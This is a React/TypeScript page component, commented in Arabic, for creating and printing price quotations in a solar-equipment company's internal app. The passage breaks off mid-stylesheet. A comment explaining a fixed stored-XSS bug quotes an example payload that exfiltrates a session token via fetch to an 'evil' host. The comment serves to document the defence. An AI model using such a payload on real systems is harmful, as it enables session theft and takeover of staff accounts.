import { COMPANY_LEGAL_AR } from '../company'
import { useEffect, useState, useRef } from 'react'
import { readMoney, money as fmtMoney } from '../utils/money'
import { useParams, useNavigate, useSearchParams } from 'react-router-dom'
import { api, type Product, type Quotation, fileUrl } from '../api'
import { useSession } from '../session'
import vstripUrl from '../assets/print/quotation-vstrip.png'
import bannerUrl from '../assets/print/quotation-banner.png'
import { matches } from '../utils/search'
import QuotationHistoryPicker from '../components/QuotationHistoryPicker'
import { numIQ as fmt, todayBaghdad } from '../utils/format'
import { askConfirm } from '../ui/dialogs'
import { swallow } from '../utils/swallow'
import { BackLink } from '../ui/BackLink'

/** buildPrintHtml: المجموع صفر وما انطلب السماح — المنادي يسأل */
const ZERO_TOTAL = '__ZERO_TOTAL__'

interface ItemRow {
  productName: string
  unit: string
  quantity: number
  unitPrice: number
  totalPrice: number
  imageBase64?: string
}

const emptyItem = (): ItemRow => ({
  productName: '',
  unit: 'قطعة',
  quantity: 1,
  unitPrice: 0,
  totalPrice: 0,
  imageBase64: '',
})


// زرّا الترتيب — بديل السحب للموبايل وللكيبورد.
const arrowBtnStyle = (disabled: boolean): React.CSSProperties => ({
  border: 'none', background: 'transparent', cursor: disabled ? 'default' : 'pointer',
  padding: 0, lineHeight: 0.9, fontSize: 9, fontFamily: 'inherit',
  color: disabled ? 'var(--bd-line)' : 'var(--t-muted)',
})

const DEFAULT_TERMS = [
  'الأسعار المذكورة أعلاه لا تشمل أجور النقل والتركيب ما لم يُذكر خلاف ذلك.',
  'عرض السعر ساري المفعول لمدة 15 يوم من تاريخه.',
  'الدفع: 50% مقدم والباقي عند التسليم.',
  'مدة التنفيذ تبدأ من تاريخ استلام الدفعة الأولى.',
  'الأسعار قابلة للتغيير حسب تقلبات السوق.',
]

export default function QuotationNew() {
  const { employee } = useSession()
  const { id } = useParams()
  const navigate = useNavigate()
  const isEdit = !!id
  // تعبئة مسبقة لما يجي من صفحة إدارة المشاريع (زر "اعمل عرض سعر") — يوفّر
  // على المستخدم إعادة كتابة بيانات الزبون والمشروع.
  const [searchParams] = useSearchParams()
  // من وين اجه المستخدم — لو اجه من إدارة المشاريع نطلعله زر "تم" يرجعه
  // مباشرة لهناك بدل ما يدور بالقائمة الجانبية.
  const returnTo = searchParams.get('returnTo')
  // ═══ عرض سعر من منظومة شمسية ═══
  // المنظومة عدها كل الأرقام (مكوّناتها بكميّاتها وأسعارها، والتسليك
  // والحدادة والتنصيب والبرمجة) — فبدل ما الإداري يعيد كتابتهن بالإيد
  // ويغلط برقم، نجيبهن من الكتالوك ونعبّي سطور العرض.
  const solarSystemId = searchParams.get('solarSystemId')
  // HTML المعاينة (نسخة الطباعة) — لما تنملي تنعرض بنافذة داخل النظام
  const [previewHtml, setPreviewHtml] = useState<string | null>(null)
  // النسخة المعروضة من الهيستوري (null = الحالية)
  const [viewSnap, setViewSnap] = useState<{ snap: Quotation; version: number } | null>(null)
  // الشروط والأحكام من الإعدادات (قرار (ع) 10-08) — الثابتة احتياط إذا ما وصلت.
  const [defaultTerms, setDefaultTerms] = useState<string[]>(DEFAULT_TERMS)
  useEffect(() => { api.getQuotationTerms().then((r) => { if (r.length) setDefaultTerms(r.map((t) => t.text)) }).catch(swallow) }, [])
  // (ع) 10-14: كل عرض بشروطه — null = يمشي على الافتراضية لحد ما تتعدّل
  const [ownTerms, setOwnTerms] = useState<string[] | null>(null)
  const terms = ownTerms ?? defaultTerms
  // نطلب المعاينة بعد ما تنحمّل البيانات — البناء يحتاج الحقول تكون جاهزة
  const [wantsPreview, setWantsPreview] = useState(false)
  const [products, setProducts] = useState<Product[]>([])
  const [customerName, setCustomerName] = useState(searchParams.get('customerName') || '')
  const [customerPhone, setCustomerPhone] = useState(searchParams.get('customerPhone') || '')
  const [customerAddress, setCustomerAddress] = useState(searchParams.get('customerAddress') || '')
  const [projectName, setProjectName] = useState(searchParams.get('projectName') || '')
  const [items, setItems] = useState<ItemRow[]>([emptyItem()])
  // ═══ سحب وإفلات لترتيب البنود ═══
  //
  // (ع): «أريد أرتب أماكن الأجهزة، أريد أخلي الأول أخير والأخير أول —
  // لازم أكو زر سحب وإفلات بجانب كل رقم».
  //
  // ⚠️ السحب بالماوس وحده ما يكفي: صفوف الجدول على الموبايل ما تنسحب
  // مريحاً، والعرض ينتسوّى بالموبايل هم. فأكو **زرّان ▲▼** بصف
  // المقبض — نفس النتيجة بضغطة، ويشتغلون بالكيبورد.
  // ⚠️ **مرجع مو حالة للمنطق**: `onDrop` يقرا القيمة من إغلاق
  // الرندر الي انبنى بيه. ولو بدا السحب وانتهى قبل ما React يعيد
  // الرسم (سحب سريع، أو جهاز بطيء يجمّع الأحداث)، المُعالج يقرا
  // `null` فالإفلات يضيع بهدوء ويحسب الموظف إن الترتيب ما ينحفظ.
  // المرجع دائماً بآخر قيمة. والحالة تبقى للمنظر وحده (الظل والتظليل).
  /** الصفوف الي انتوسّع سعرهن («١.٥ ← ١٬٥٠٠») — نگوله شنو انحفظ. */
  const [expanded, setExpanded] = useState<Record<number, string>>({})
  const dragIndexRef = useRef<number | null>(null)
  const [dragIndex, setDragIndex] = useState<number | null>(null)
  const [overIndex, setOverIndex] = useState<number | null>(null)
  const startDrag = (i: number) => { dragIndexRef.current = i; setDragIndex(i) }
  const endDrag = () => { dragIndexRef.current = null; setDragIndex(null); setOverIndex(null) }

  /** ينقل البند من محل لمحل — مصدر وحد لكل طرق الترتيب. */
  const moveItem = (from: number, to: number) => {
    setItems((prev) => {
      if (from === to || from < 0 || to < 0 || from >= prev.length || to >= prev.length) return prev
      const next = [...prev]
      const [row] = next.splice(from, 1)
      next.splice(to, 0, row)
      return next
    })
  }

  // نجلب المنظومة ونحوّلها سطور عرض سعر. الأسعار تجي من الباك إند
  // محسوبة بأسعار المخزن اليوم — نفس الرقم الي يشوفه الإداري بالكتالوك.
  useEffect(() => {
    if (!solarSystemId) return
    api.getSolarSystem(solarSystemId).then((sys) => {
      const rows: ItemRow[] = []
      const push = (name: string, qty: number, unitPrice: number, unit = 'قطعة') => {
        // 🔴 چان `unitPrice <= 0` — يعني أي بند سعره صفر **ينرمى**
        // بالكامل من العرض المستورد. و(ع) كال: «أكو مرات يكون السعر
        // بالبوينتات لو السعر صفر». البند المجاني (هدية أو ضمان) لازم
        // يطلع بالعرض بصفره، لأن الزبون لازم يشوف إنه داخل بالاتفاق.
        if (qty <= 0 || unitPrice < 0) return
        rows.push({ productName: name, unit, quantity: qty, unitPrice, totalPrice: qty * unitPrice })
      }
      if (sys.panel) push(sys.panel.name, sys.panelQty, sys.panel.price, 'لوح')
      if (sys.inverter) push(sys.inverter.name, sys.inverterQty, sys.inverter.price, 'جهاز')
      if (sys.battery) push(sys.battery.name, sys.batteryQty, sys.battery.price, 'بطارية')
      if (sys.board) push(sys.board.name, 1, sys.board.price, 'قطعة')
      push('التسليكات والكابلات', 1, sys.price.wiring, 'مجموعة')
      push('أعمال الحدادة والتشكيل', 1, sys.price.iron, 'مجموعة')
      push('التنصيب والتثبيت', 1, sys.price.install, 'خدمة')
      push('البرمجة والضبط', 1, sys.price.program, 'خدمة')
      push('الضمان الممتد', 1, sys.price.warranty, 'خدمة')
      if (rows.length > 0) setItems(rows)
      setProjectName((prev) => prev || `منظومة طاقة شمسية ${sys.capacity} — ${sys.brand} ${sys.model}`)
    }).catch(swallow)
     
  }, [solarSystemId])
  const [discountPercent, setDiscountPercent] = useState(0)
  // بلاغ #66 (11-30): ضريبة نسبة من المبلغ بعد الخصم وتنضاف عليه
  const [taxPercent, setTaxPercent] = useState(0)
  // النص الي يكتبه الموظف بخانة مبلغ الخصم (null = اعرض المحسوب من النسبة)
  const [discountAmountText, setDiscountAmountText] = useState<string | null>(null)
  const [duration, setDuration] = useState('')
  // (ع) 11-07: صلاحية العرض — فاضي بالإنشاء = ١٥ يوم من اليوم (الخادم يحطها)
  const [validUntil, setValidUntil] = useState('')
  // بلاغ #61 (11-27): خانة توقيع الزبون — للعروض الي تنضاف للعقود
  const [customerSignature, setCustomerSignature] = useState(false)
  const [notes, setNotes] = useState('')
  const [quotationNumber, setQuotationNumber] = useState('')
  const [loadingQuotation, setLoadingQuotation] = useState(isEdit)
  const [submitting, setSubmitting] = useState(false)
  const [statusMsg, setStatusMsg] = useState<{ text: string; type: 'ok' | 'err' } | null>(null)
  const [activeAutocomplete, setActiveAutocomplete] = useState<number | null>(null)
  const [showProductModal, setShowProductModal] = useState(false)
  const [pmName, setPmName] = useState('')
  const [pmSaving, setPmSaving] = useState(false) // (دازاي 11-15) قفل الحفظ المزدوج — الزر ينقفل لحد ما يرجع الجواب
  const [pmUnit, setPmUnit] = useState('قطعة')
  const [pmPrice, setPmPrice] = useState(0)
  const [pmImage, setPmImage] = useState('')
  const [pmStatus, setPmStatus] = useState('')
  const autocompleteRefs = useRef<(HTMLDivElement | null)[]>([])
  const [dropdownRect, setDropdownRect] = useState<{ top: number; left: number; width: number } | null>(null)

  const showStatus = (text: string, type: 'ok' | 'err') => {
    setStatusMsg({ text, type })
    setTimeout(() => setStatusMsg(null), 6000)
  }

  useEffect(() => {
    api.getProducts().then((rows) => setProducts(rows ?? [])).catch(swallow)
  }, [])

  // من إدارة المشاريع: إذا المشروع عنده عرض نفتحه للتعديل بدل عرض جديد
  useEffect(() => {
    const pid = searchParams.get('projectId')
    if (id || !pid) return
    api.getQuotationByProject(pid).then((q) => {
      if (q) navigate(`/quotations/${q.id}/edit${returnTo ? `?returnTo=${encodeURIComponent(returnTo)}` : ''}`, { replace: true })
    }).catch(swallow)
  }, [id, searchParams, navigate, returnTo])

  useEffect(() => {
    if (!id) return
    // id is a route param but could theoretically change without remount; re-arm the
    // loading flag via a microtask to avoid a synchronous setState in the effect body.
    queueMicrotask(() => setLoadingQuotation(true))
    api.getQuotation(id)
      .then((q) => {
        setCustomerName(q.customerName)
        setCustomerPhone(q.customerPhone || '')
        setCustomerAddress(q.customerAddress || '')
        setProjectName(q.projectName || '')
        setQuotationNumber(q.quotationNumber)
        setDiscountPercent(q.discountPercent)
        setTaxPercent(q.taxPercent ?? 0)
        setDuration(q.duration || '')
        setValidUntil(q.validUntil ? q.validUntil.slice(0, 10) : '')
        setCustomerSignature(!!q.customerSignature)
        setNotes(q.notes || '')
        setOwnTerms(q.terms && q.terms.length ? q.terms : null)
        setItems(q.items.length > 0 ? q.items.map((it) => ({
          imageBase64: it.imageBase64 || '',
          productName: it.productName,
          unit: it.unit,
          quantity: it.quantity,
          unitPrice: it.unitPrice,
          totalPrice: it.totalPrice,
        })) : [emptyItem()])
      })
      .catch((err) => showStatus('تعذر تحميل عرض السعر: ' + (err instanceof Error ? err.message : ''), 'err'))
      .finally(() => {
        setLoadingQuotation(false)
        // ?preview=1 يجي من زر "معاينة" بقائمة عروض الأسعار: نفتح نسخة
        // الطباعة مباشرةً بدل شاشة التعديل، ومن داخلها يقدر يعدّل أو
        // يسوي عرض جديد.
        if (searchParams.get('preview') === '1') setWantsPreview(true)
      })
  }, [id, searchParams])

  useEffect(() => {
    const handler = (e: MouseEvent) => {
      const isInsideAny = autocompleteRefs.current.some(
        (ref) => ref && ref.contains(e.target as Node)
      )
      if (!isInsideAny) setActiveAutocomplete(null)
    }
    document.addEventListener('mousedown', handler)
    return () => document.removeEventListener('mousedown', handler)
  }, [])

  // اللستة المنسدلة تنرندر بـ position: fixed حتى ما تنقص/تنقطع داخل صندوق
  // الجدول (اللي عنده overflowX: auto يقص أي محتوى زايد بالطول عمودياً بعد
  // ما المتصفح يفرض overflow-y: auto تلقائياً بنفس الوقت). لازم نحسب مكانها
  // بالنسبة للشاشة كل ما تنفتح أو تنحرك الصفحة.
  useEffect(() => {
    // eslint-disable-next-line react-hooks/set-state-in-effect
    if (activeAutocomplete === null) { setDropdownRect(null); return }
    const update = () => {
      const el = autocompleteRefs.current[activeAutocomplete]
      if (!el) return
      const r = el.getBoundingClientRect()
      setDropdownRect({ top: r.bottom, left: r.left, width: r.width })
    }
    update()
    window.addEventListener('scroll', update, true)
    window.addEventListener('resize', update)
    return () => {
      window.removeEventListener('scroll', update, true)
      window.removeEventListener('resize', update)
    }
  }, [activeAutocomplete])

  const today = todayBaghdad()

  const grandTotal = items.reduce((sum, item) => sum + item.totalPrice, 0)
  // ⚠️ بلا Math.round: الخادم يحسبها بلا تقريب، فالتقريب هنا يخلي
  // الي يشوفه الموظف بالشاشة غير الي ينحفظ ويطلع بالعرض المطبوع.
  const discountValue = grandTotal * (discountPercent / 100)
  const taxValue = (grandTotal - discountValue) * (taxPercent / 100)
  const netTotal = grandTotal - discountValue + taxValue

  const updateItem = (index: number, changes: Partial<ItemRow>) => {
    setItems((prev) =>
      prev.map((item, i) => {
        if (i !== index) return item
        const updated = { ...item, ...changes }
        updated.totalPrice = updated.quantity * updated.unitPrice
        return updated
      }),
    )
  }

  const handleProductSelect = (index: number, product: Product) => {
    updateItem(index, {
      productName: product.name,
      unit: product.unit || 'قطعة',
      unitPrice: product.defaultPrice ?? 0,
      imageBase64: product.imageBase64 || '',
    })
    setActiveAutocomplete(null)
  }

  const addRow = () => setItems((prev) => [...prev, emptyItem()])
  const removeRow = (index: number) => {
    if (items.length <= 1) {
      showStatus('لا يمكن الحذف', 'err')
      return
    }
    setItems((prev) => prev.filter((_, i) => i !== index))
  }

  const handleSubmit = async () => {
    if (!customerName.trim()) { showStatus('الرجاء إدخال اسم الزبون', 'err'); return }
    const validItems = items.filter((it) => it.productName.trim())
    if (validItems.length === 0) { showStatus('الرجاء ملء جميع أسماء المنتجات', 'err'); return }

    setSubmitting(true)
    showStatus('جاري الحفظ...', 'ok')
    try {
      const itemsPayload = validItems.map(it => ({
        // الصورة تنحفظ وية البند، وإلا المعاينة بعد الحفظ تطلع فارغة
        imageBase64: it.imageBase64 || undefined,
        productName: it.productName,
        unit: it.unit,
        quantity: it.quantity,
        unitPrice: it.unitPrice,
        totalPrice: it.quantity * it.unitPrice,
      }))
      if (isEdit && id) {
        await api.updateQuotation(id, {
          customerName,
          customerPhone: customerPhone || undefined,
          customerAddress: customerAddress || undefined,
          projectName: projectName || undefined,
          items: itemsPayload,
          discountPercent,
          taxPercent,
          duration: duration || undefined,
          notes: notes || undefined,
          terms: terms.filter((t) => t.trim()),
          validUntil: validUntil || undefined,
          customerSignature,
        })
        showStatus('تم حفظ التعديلات بنجاح ✓', 'ok')
      } else {
        const created = await api.createQuotation({
          projectId: searchParams.get('projectId') || undefined,
          customerName,
          customerPhone: customerPhone || undefined,
          customerAddress: customerAddress || undefined,
          projectName: projectName || undefined,
          items: itemsPayload,
          grandTotal,
          discountValue,
          netTotal,
          discountPercent,
          taxPercent,
          duration: duration || undefined,
          notes: notes || undefined,
          terms: terms.filter((t) => t.trim()),
          createdByEmployeeId: employee?.id,
          validUntil: validUntil || undefined,
          customerSignature,
        })
        showStatus('تم الحفظ بنجاح ✓', 'ok')
        // بعد أول حفظ نصير على نفس العرض — الحفظ الثاني يعدّله مو يسوي عرض جديد
        navigate(`/quotations/${created.id}/edit${returnTo ? `?returnTo=${encodeURIComponent(returnTo)}` : ''}`, { replace: true })
      }
    } catch (err) {
      showStatus('خطأ: ' + (err instanceof Error ? err.message : 'حدث خطأ'), 'err')
    } finally {
      setSubmitting(false)
    }
  }

  // esc يهرّب أي نص قبل ما ينحط داخل HTML.
  //
  // ثغرة كانت هنا (Stored XSS): اسم الزبون/المشروع/المنتج جانت تنحط بالـHTML
  // نياً. موظف عنده صلاحية عرض سعر يقدر يخزن مثلاً:
  //   <img src=x onerror="fetch('https://evil/?t='+localStorage.authToken)">
  // وأول ما الإداري يفتح المعاينة ينسرق توكن جلسته وينفّذ عمليات بصلاحياته.
  const esc = (v: unknown): string =>
    String(v ?? '')
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#39;')

  // الصور داخل src: نسمح بشكلين بس — data:image قديمة، ومسار /api/files/
  // الجديد (الصور انترحّلت للتخزين ومعادت base64). أي شي ثاني
  // (javascript: مثلاً) ينرفض.
  //
  // ⚠️ مسار الملف لازم يمرّ بـfileUrl() حتى ينضاف توكن ?ft= — بدونه
  // نافذة الطباعة تطلب الصورة بلا هيدر Authorization فترجع 401
  // وتنعرض فارغة.
  const safeImg = (v: string | undefined | null): string => {
    if (!v) return ''
    if (/^data:image\/(png|jpe?g|gif|webp|svg\+xml);base64,[A-Za-z0-9+/=]+$/.test(v)) return v
    if (/^\/api\/files\/[A-Za-z0-9._/-]+$/.test(v)) return fileUrl(v)
    return ''
  }

  // buildPrintHtml يبني نفس النسخة الي تنطبع بالضبط — نستعملها للطباعة
  // وللمعاينة سوه، حتى المعاينة تكون طبق الأصل للمطبوع مو شي ثاني.
  // (11-04 — ٧ب) الدالة تبقى متزامنة: المجموع صفر = ترجّع ZERO_TOTAL، والمنادي يسأل بـ askConfirm ويعيد بـ allowZero
  const buildPrintHtml = (withImages = true, snap: Quotation | null = null, allowZero = false): string | null => {
    // snap = نسخة قديمة من الهيستوري: نبني طباعتها بنفس الشكل بدون ما نلمس الحالة
    const cur = snap
      ? {
          customerName: snap.customerName, customerPhone: snap.customerPhone || '', customerAddress: snap.customerAddress || '',
          projectName: snap.projectName || '', quotationNumber: snap.quotationNumber, discountPercent: snap.discountPercent, taxPercent: snap.taxPercent ?? 0, taxValue: snap.taxValue ?? 0,
          notes: snap.notes || '', grandTotal: snap.grandTotal, discountValue: snap.discountValue,
          netTotal: snap.netTotal, today: (snap.createdAt || '').slice(0, 10) || today,
          items: (snap.items ?? []).map((it): ItemRow => ({ imageBase64: it.imageBase64 || '', productName: it.productName, unit: it.unit || '', quantity: it.quantity, unitPrice: it.unitPrice, totalPrice: it.totalPrice })),
        }
      : { customerName, customerPhone, customerAddress, projectName, quotationNumber, discountPercent, taxPercent, taxValue, notes, grandTotal, discountValue, netTotal, today, items }
    return buildPrintHtmlFrom(allowZero, withImages, cur.customerName, cur.customerPhone, cur.customerAddress, cur.projectName, cur.quotationNumber,
      cur.discountPercent, cur.notes, cur.grandTotal, cur.discountValue, cur.netTotal, cur.today, cur.items,
      snap ? (snap.terms?.length ? snap.terms : defaultTerms) : terms, snap ? !!snap.customerSignature : customerSignature, cur.taxPercent, cur.taxValue)
  }
  const htmlOrAskZero = async (withImages: boolean, snap: Quotation | null): Promise<string | null> => {
    const html = buildPrintHtml(withImages, snap)
    if (html !== ZERO_TOTAL) return html
    const ok = await askConfirm('المجموع الكلي صفر — أي إن كل البنود بلا سعر أو بلا عدد.\n\nهل أنت متأكد أنك تريد طباعة العرض هكذا؟ (اضغط إلغاء لمراجعة الأسعار والأعداد)', { okLabel: 'نعم، اطبع' })
    return ok ? buildPrintHtml(withImages, snap, true) : null
  }
  const buildPrintHtmlFrom = (allowZero: boolean, withImages: boolean, customerName: string, customerPhone: string, customerAddress: string,
    projectName: string, quotationNumber: string, discountPercent: number, notes: string,
    grandTotal: number, discountValue: number, netTotal: number, today: string, items: ItemRow[], terms: string[], withSignature = false, taxPercent = 0, taxValue = 0): string | null => {
    if (!customerName.trim()) {
      showStatus('الرجاء إدخال اسم الزبون قبل الطباعة', 'err')
      return null
    }
    const validItems = items.filter((it) => it.productName.trim())
    const qdate = today

    // ── حارس المجموع الصفري ──
    // عرض سعر مجموعه صفر ما يصير يوصل الزبون. أكو بنود مجانية أحياناً،
    // بس **العرض كله** بصفر يعني نسينا نحط الأسعار أو العدد — وهذا
    // انصار فعلاً: عرض بـ١١ بند وكل الأعمدة صفر انطبع وانرسل.
    if (validItems.length > 0 && grandTotal === 0) {
      if (!allowZero) return ZERO_TOTAL
    }

    // ═══ كم بند يدخل بالصفحة؟ نقيس، ما نخمّن ═══
    //
    // كان مكتوب بالكود «٦ بنود بالصفحة الأولى، ١٠ بالباقيات» — أرقام
    // ثابتة ما لها علاقة بالمساحة الحقيقية. النتيجة إن عرض بـ١٠ بنود
    // يطلع: ٦ بنود، بعدها **نص صفحة فاضية**، وبعدين الباقي بصفحة
    // ثانية. والزبون يستلم عرض يبين ناقص.
    //
    // وأي رقم ثابت ثاني راح ينكسر بنفس الطريقة: اسم منتج طويل ينلف
    // بسطرين فيصير الصف أطول، وبند بلا صورة أقصر بكثير. فما اكو رقم
    // صحيح — اكو **قياس**.
    //
    // fitRows تبني الصفحة فعلياً بإطار مخفي وتشوف أي صف يطلع برّا
    // حدود المساحة. ما ننتظر تحميل الصور: عرض وارتفاع الصورة مثبتين
    // بالـCSS فالتخطيط محسوم من غير ما توصل الصورة.
    const fitRows = (buildPage: (rowsHtml: string) => string, rowsHtml: string[], trailingHtml = ''): number => {
      if (rowsHtml.length === 0) return 0
      const frame = document.createElement('iframe')
      // برّا الشاشة مو display:none — المخفي ما ينحسبله تخطيط أصلاً
      frame.style.cssText = 'position:fixed;left:-9999px;top:0;width:210mm;height:297mm;border:0;visibility:hidden'
      document.body.appendChild(frame)
      try {
        const doc = frame.contentDocument
        if (!doc) return rowsHtml.length
        doc.open()
        // نبني الصفحة ومعاها الصف الملحق (المجموع) لو موجود، حتى
        // نقيس ارتفاعه الحقيقي بدل ما نخمّنه برقم.
        doc.write(`${docHead}${buildPage(rowsHtml.join('') + trailingHtml)}</body></html>`)
        doc.close()

        const content = doc.querySelector('.content') as HTMLElement | null
        const allTrs = Array.from(doc.querySelectorAll('.data-table tbody tr')) as HTMLElement[]
        if (!content || allTrs.length === 0) return rowsHtml.length

        // ارتفاع الصف الملحق ينقاس من الصفحة نفسها. ⚠️ لا تحطه رقماً
        // ثابتاً: هذا بالضبط الي خلّى صف المجموع ينقص من تحت ويلزك
        // بالبانر — حجزنا ٤٤ بكسل وهو أطول من هيچي.
        let reserve = 0
        const itemTrs = allTrs
        if (trailingHtml) {
          const last = allTrs[allTrs.length - 1]
          const r = last.getBoundingClientRect()
          // + هامش الجدول السفلي حتى ما يلزك بحافة المساحة
          reserve = r.height + 8
          itemTrs.pop()
        }

        // آخر نقطة مسموحة: أسفل المحتوى ناقص الحشوة السفلى (محجوزة
        // للبانر) وناقص مساحة الصف الملحق.
        const padBottom = parseFloat(frame.contentWindow?.getComputedStyle(content).paddingBottom || '0')
        const limit = content.getBoundingClientRect().bottom - padBottom - reserve

        let fit = 0
        for (const tr of itemTrs) {
          if (tr.getBoundingClientRect().bottom > limit) break
          fit++
        }
        // صف واحد على الأقل، وإلا ندخل بحلقة لا تنتهي
        return Math.max(1, fit)
      } finally {
        frame.remove()
      }
    }

    const makeItemRow = (item: typeof validItems[number], idx: number) => {
      const safeSrc = safeImg(item.imageBase64)
      const imgCell = withImages
        ? (safeSrc
          ? `<img src="${safeSrc}" style="width:55px;height:55px;object-fit:contain;border-radius:6px;border:1px solid var(--bd-line);background:#fafafa;display:block;margin:0 auto;">`
          : `<div style="width:55px;height:55px;background:#f0f2f8;border-radius:6px;display:flex;align-items:center;justify-content:center;font-size:26px;margin:0 auto;">📦</div>`)
        : ''
      return `<tr>
        <td class="col-no">${idx + 1}</td>
        ${withImages ? `<td class="col-img">${imgCell}</td>` : ''}
        <td class="col-item">${esc(item.productName)}</td>
        <td class="col-unit">${esc(item.unit || '-')}</td>
        <td class="col-qty">${esc(item.quantity)}</td>
        <td class="col-price">${fmt(item.unitPrice)}</td>
        <td class="col-total">${fmt(item.totalPrice)}</td>
      </tr>`
    }

    const tableHead = `<thead><tr>
        <th class="col-no">NO.</th>
        ${withImages ? '<th class="col-img">الصورة</th>' : ''}
        <th class="col-item">البيان/المنتج/الخدمة</th>
        <th class="col-unit">الوحدة</th>
        <th class="col-qty">العدد</th>
        <th class="col-price">السعر (د.ع)</th>
        <th class="col-total">الاجمالي (د.ع)</th>
      </tr></thead>`

    const colSpan = withImages ? 6 : 5
    const grandRowHtml = `<tr class="grand-total-row">
      <td colspan="${colSpan}" class="grand-total-label">المجموع الكلي</td>
      <td class="col-total">${fmt(grandTotal)}</td>
    </tr>`

    const headerHtml = `<div class="header">
      <div class="header-right">
        <div class="header-company-ar">${COMPANY_LEGAL_AR}</div>
        <div class="header-company-en">Al-Amani for General Trading, Real Estate & Commercial Agencies LLC</div>
      </div>
      <div class="header-left">
        <div class="header-left-text">متخصصون في منظومات<br>الطاقة الشمسية والشبكات</div>
      </div>
    </div>`

    const pageShell = (inner: string) => `<div class="page">
  <div class="vstrip"><img src="${_IMG_VSTRIP}" alt=""></div>
  <div class="fbanner"><img src="${_IMG_FBANNER}" alt=""></div>
  <div class="content">${inner}</div>
</div>`

    const docHead = `<!DOCTYPE html><html dir="rtl" lang="ar"><head><meta charset="UTF-8">
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700&family=Tajawal:wght@400;500;700&family=Amiri:wght@400;700&display=swap" rel="stylesheet">
<style>
@page { size: A4; margin: 0; }
* { margin: 0; padding: 0; box-sizing: border-box; }
body { background: #fff; margin: 0; padding: 0; -webkit-print-color-adjust: exact; print-color-adjust: exact; font-family: 'Cairo', 'Tajawal', sans-serif; direction: rtl; }
.page { width: 210mm; height: 297mm; position: relative; overflow: hidden; page-break-after: always; background: #fff; }
.page:last-child { page-break-after: auto; }
.vstrip { position: absolute; top: 0; right: 0; width: 26mm; height: 297mm; z-index: 10; pointer-events: none; }
.vstrip img { width: 100%; height: 100%; object-fit: cover; object-position: center; display: block; }
.fbanner { position: absolute; bottom: 0; left: 0; right: 0; height: 19mm; z-index: 10; pointer-events: none; }
.fbanner img { width: 100%; height: 100%; object-fit: cover; object-position: center; display: block; }
.content { position: relative; z-index: 5; padding: 10mm 30mm 21mm 10mm; height: 100%; display: flex; flex-direction: column; }
.header { display: flex; justify-content: space-between; align-items: flex-start; margin-bottom: 6px; padding-bottom: 8px; border-bottom: 1.5px solid #47528f; }
.header-left { text-align: left; flex: 1; }
.header-left-text { font-family: 'Cairo', sans-serif; font-size: 17px; font-weight: 700; color: #47528f; line-height: 1.4; }
.header-right { text-align: right; flex: 1.5; }
.header-company-ar { font-family: 'Cairo', sans-serif; font-size: 17px; font-weight: 700; color: #47528f; line-height: 1.4; }
.header-company-en { font-family: 'Cairo', sans-serif; font-size: 12px; font-weight: 600; color: #c97a3a; margin-top: 2px; }
.info-row-p1 { display: flex; justify-content: space-between; margin: 16px 0 12px 0; }
.info-row-p1 .info-item { flex: 1 1 0; min-width: 0; display: flex; flex-direction: column; gap: 6px; padding: 4px 0; }
.info-row-p1 .info-item .label { font-size: 13px; font-weight: 700; color: #47528f; white-space: nowrap; }
.info-row-p1 .info-item .value { font-size: 14px; font-weight: 400; color: #47528f; margin-top: 5px; }
.info-row-p2 { display: flex; flex-wrap: nowrap; gap: 12px; margin: 14px 0 10px 0; width: 85%; }
.info-row-p2 .info-item { flex: 1 1 0; min-width: 0; display: flex; flex-direction: column; gap: 6px; padding: 4px 0; }
.info-row-p2 .info-item .label { font-size: 13px; font-weight: 700; color: #47528f; white-space: nowrap; }
.info-row-p2 .info-item .value { font-size: 14px; font-weight: 400; color: #47528f; min-height: 22px; }
.title-right { font-size: 15px; font-weight: 700; color: #47528f; text-align: right; margin: 10px 0 6px 0; }
.title-center { font-size: 15px; font-weight: 700; color: #47528f; text-align: center; margin: 12px 0 8px 0; }
.hr { border: none; border-top: 1.5px solid #47528f; margin: 8px 0; }
.hr-light { border-top: 1px solid #a0a8c8; margin: 10px 0; }
.data-table { width: 100%; border-collapse: collapse; margin: 10px 0 6px 0; font-size: 14px; }
.data-table thead th { background: #fbede2; color: #47528f; padding: 9px 6px; text-align: center; font-weight: 700; font-size: 13px; border: none; font-family: 'Cairo', sans-serif; }
.data-table tbody td { padding: 8px 6px; text-align: center; color: #47528f; border: none; font-weight: 600; font-size: 14px; font-family: 'Tajawal', sans-serif; }
.data-table .col-no { width: 6%; }
.data-table .col-img { width: 60px; text-align: center; padding: 4px; }
.data-table .col-item { width: ${withImages ? '30%' : '40%'}; text-align: right; padding-right: 12px; font-family: 'Amiri', serif; font-size: 15px; }
.data-table .col-unit { width: 11%; }
.data-table .col-qty { width: 9%; }
.data-table .col-price { width: 14%; }
.data-table .col-total { width: 14%; }
.grand-total-row { background-color: #d4ddef !important; }
.grand-total-row td { font-weight: 700; font-size: 16px; padding: 11px 6px; font-family: 'Amiri', serif; background-color: #d4ddef !important; }
.grand-total-label { text-align: right !important; padding-right: 24px !important; font-size: 16px; background-color: #d4ddef !important; }
.summary-list { margin: 8px 0 12px 0; width: 70%; }
.summary-item { display: flex; justify-content: space-between; align-items: center; padding: 7px 0; font-size: 15px; color: #47528f; }
.summary-item.highlight { font-weight: 700; }
.summary-item .sum-label { font-weight: 600; font-size: 15px; }
.summary-item .sum-value { font-weight: 900; font-size: 16px; font-family: 'Amiri', serif; direction: rtl; }
.tt { color: black; }
.notes-title { font-size: 15px; font-weight: 700; color: #47528f; margin-bottom: 0; text-align: right; }
.notes-content { font-size: 14px; color: #47528f; padding: 10px 0 6px 0; text-align: right; font-family: 'Amiri', serif; }
.terms-list { list-style: none; padding: 0; margin: 8px 0; }
.terms-list li { position: relative; padding-right: 28px; margin-bottom: 7px; font-size: 13px; line-height: 1.7; color: #47528f; font-family: 'Amiri', serif; }
.terms-list li .num { position: absolute; right: 0; top: 0; font-weight: 700; color: #47528f; font-family: 'Amiri', serif; }
.thank-section { margin-top: auto; text-align: center; padding: 14px 10px 6px 10px; }
.thank-title { font-size: 17px; font-weight: 700; color: #47528f; margin-bottom: 10px; font-family: 'Amiri', serif; }
.thank-text { font-size: 13px; line-height: 1.9; color: #47528f; margin-bottom: 12px; font-family: 'Amiri', serif; }
.signature { font-size: 16px; font-weight: 700; color: #c97a3a; font-family: 'Amiri', serif; }
.sign-box { display: flex; gap: 18px; margin: 14px 0 6px; }
